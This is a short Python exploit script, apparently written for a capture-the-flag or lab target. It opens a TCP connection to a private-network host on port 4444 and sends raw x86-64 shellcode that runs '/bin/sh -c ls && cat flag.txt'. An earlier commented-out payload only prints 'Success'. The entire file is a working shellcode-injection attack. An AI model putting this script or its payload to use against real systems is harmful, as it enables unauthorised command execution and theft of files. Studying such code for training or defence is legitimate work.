#!/usr/bin/env python3
import socket
import time

# ------------------------------------------------------------
# 1️⃣  Target address – replace with the real IP of the server
# ------------------------------------------------------------
HOST = "10.10.1.131"          # e.g. "192.168.1.10"
PORT = 4444

# ------------------------------------------------------------
# 2️⃣  The raw Linux‑x86‑64 shellcode (44 bytes)
#      This version prints “Success” (the same payload you got from msfvenom)
# ------------------------------------------------------------
#shellcode = (
#    b"\x48\xb8\x2f\x62\x69\x6e\x2f\x73\x68\x00\x99"
#    b"\x50\x54\x5f\x52\x66\x68\x2d\x63\x54\x5e\x52"
#    b"\xe8\x08\x00\x00\x00\x53"
#    b"\x75\x63\x63\x65\x73\x73\x00"
#    b"\x56\x57\x54\x5e\x6a\x3b\x58\x0f\x05"
#)

shellcode =  b""
shellcode += b"\x48\xb8\x2f\x62\x69\x6e\x2f\x73\x68\x00\x99"
shellcode += b"\x50\x54\x5f\x52\x66\x68\x2d\x63\x54\x5e\x52"
shellcode += b"\xe8\x13\x00\x00\x00\x6c\x73\x20\x26\x26\x20"
shellcode += b"\x63\x61\x74\x20\x66\x6c\x61\x67\x2e\x74\x78"
shellcode += b"\x74\x00\x56\x57\x54\x5e\x6a\x3b\x58\x0f\x05"

# ------------------------------------------------------------
# 3️⃣  Open a TCP connection, send the bytes, close
# ------------------------------------------------------------
def main() -> None:
    # Connect to the vulnerable server
    with socket.create_connection((HOST, PORT)) as s:
        # Small pause – not strictly required, just gives the server a chance
        # to finish its accept() before we start sending.
        time.sleep(0.1)

        # Send the whole shellcode in one go
        s.sendall(shellcode)

    print("Payload sent ️✅")

if __name__ == "__main__":
    main()

